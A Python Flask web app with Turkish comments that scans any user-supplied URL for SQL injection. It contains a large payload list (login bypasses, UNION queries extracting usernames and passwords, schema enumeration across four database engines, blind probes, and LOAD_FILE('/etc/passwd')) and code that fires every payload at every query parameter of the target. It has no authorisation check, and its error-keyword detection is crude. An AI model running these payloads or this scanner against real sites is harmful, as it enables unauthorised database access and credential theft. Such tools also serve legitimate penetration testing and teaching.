from flask import Flask, request, render_template
import requests
import urllib.parse

app = Flask(__name__)

# SQL Injection payload listesi (Genişletilmiş)
payloads = [
    # Temel Eşitlik Kontrolü
    "' OR '1'='1",
    "' OR 1=1 -- ",
    "' OR 1=1 #",
    "' OR 1=1/*",

    # Yorumlar ve Kapatma
    "' --",
    "' #",
    "'/*",
    "/*",
    "-- ",
    "#",

    # Hedef Belirtilmiş Kullanıcılar ve Veritabanı İşlemleri
    "admin' --",
    "admin' #",
    "admin'/*",
    "' OR 'a'='a",
    "') OR ('1'='1",
    "' OR 1=1 LIMIT 1 -- ",
    "' UNION SELECT 1,2,3,4 -- ",
    "' UNION SELECT NULL, NULL, NULL, NULL -- ",
    "' UNION SELECT username, password FROM users -- ",
    "' UNION SELECT table_name, column_name FROM information_schema.columns -- ",

    # Veritabanı Tipi ve İşlem Kontrolü
    "' OR 1=1 AND 1=1",
    "' OR 1=1 AND 2=2",
    "' OR 1=1 AND 3=3",
    "' AND 1=2 --",
    "' OR 1=1 HAVING 1=1 -- ",
    "' OR 1=1 GROUP BY NULL -- ",
    "' OR 1=1 ORDER BY 1 -- ",
    "' OR 1=1 UNION SELECT NULL, user(), NULL -- ",

    # Veritabanı İncelemesi ve Çekişmesi
    "' AND 1=1 HAVING 1=1 -- ",
    "' AND 1=2 HAVING 1=1 -- ",
    "' AND 1=1 UNION SELECT user() -- ",
    "' AND 1=1 UNION SELECT database() -- ",
    "' AND 1=1 UNION SELECT version() -- ",
    "' AND 1=1 UNION SELECT table_name FROM information_schema.tables -- ",

    # Daha Karmaşık ve Zorlu Payload'lar
    "' AND ASCII(SUBSTRING((SELECT database()), 1, 1)) > 64 -- ",
    "' AND SUBSTRING((SELECT table_name FROM information_schema.tables LIMIT 1), 1, 1) = 'a' -- ",
    "' AND (SELECT COUNT(*) FROM information_schema.tables) > 10 -- ",
    "' OR (SELECT LENGTH(password) FROM users WHERE username='admin') > 10 -- ",
    "' UNION SELECT NULL, NULL, NULL, CONCAT(username, ':', password) FROM users -- ",
    "' UNION SELECT NULL, NULL, NULL, LOAD_FILE('/etc/passwd') -- ",
    "' AND EXISTS(SELECT * FROM users WHERE username='admin') -- ",

    # SQL Enjeksiyon Başarısızlık Durumlarını Test Etmek İçin
    "' OR 'x'='y'",
    "' OR 'x'='x' -- ",
    "' OR '1'='1' AND 'x'='x'",
    "' OR 1=1 AND 'x'='x'",

    # Hedef Parametreye Göre Özelleştirilmiş Payload'lar
    # Form parametreleri
    "username=' OR 1=1 --",
    "password=' OR 1=1 --",
    "email=' OR 1=1 --",
    "id=1' OR 1=1 --",
    "user=' OR 1=1 --",
    "search=' UNION SELECT username, password FROM users --",

    # Cookie Parametreleri
    "cookie_name=' OR '1'='1' --",
    "user_token=' UNION SELECT null, username, password FROM users --",

    # Veritabanı Türüne Özel Payloadlar
    # MySQL
    "' AND 1=1 UNION SELECT null, table_name FROM information_schema.tables -- ",
    "' AND 1=1 UNION SELECT null, column_name FROM information_schema.columns -- ",
    "' AND 1=1 UNION SELECT null, version() -- ",

    # PostgreSQL
    "' AND 1=1 UNION SELECT null, table_name FROM pg_tables -- ",
    "' AND 1=1 UNION SELECT null, column_name FROM information_schema.columns -- ",
    "' AND 1=1 UNION SELECT null, version() -- ",

    # Oracle
    "' AND 1=1 UNION SELECT null, table_name FROM all_tables -- ",
    "' AND 1=1 UNION SELECT null, column_name FROM all_tab_columns -- ",
    "' AND 1=1 UNION SELECT null, user FROM dual -- ",

    # Microsoft SQL Server
    "' AND 1=1 UNION SELECT null, table_name FROM information_schema.tables -- ",
    "' AND 1=1 UNION SELECT null, column_name FROM information_schema.columns -- ",
    "' AND 1=1 UNION SELECT null, @@version -- "
]

# SQL Injection testi fonksiyonu
def test_sql_injection(url):
    parsed_url = urllib.parse.urlparse(url)
    query_params = urllib.parse.parse_qs(parsed_url.query)
    results = []

    for param in query_params:
        for payload in payloads:
            test_params = query_params.copy()
            test_params[param] = payload
            test_query = urllib.parse.urlencode(test_params, doseq=True)
            test_url = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}?{test_query}"
            try:
                response = requests.get(test_url, timeout=5)
                # SQL hatası içeren yanıtları kontrol etme
                if any(error in response.text.lower() for error in ["sql", "syntax", "mysql", "exception", "error"]):
                    results.append((param, payload, test_url))
            except requests.exceptions.RequestException:
                pass
    return results

@app.route("/", methods=["GET", "POST"])
def index():
    results = None
    if request.method == "POST":
        target_url = request.form.get("url")
        if target_url:
            results = test_sql_injection(target_url)
    return render_template("index.html", results=results)

if __name__ == "__main__":
    app.run(debug=True)
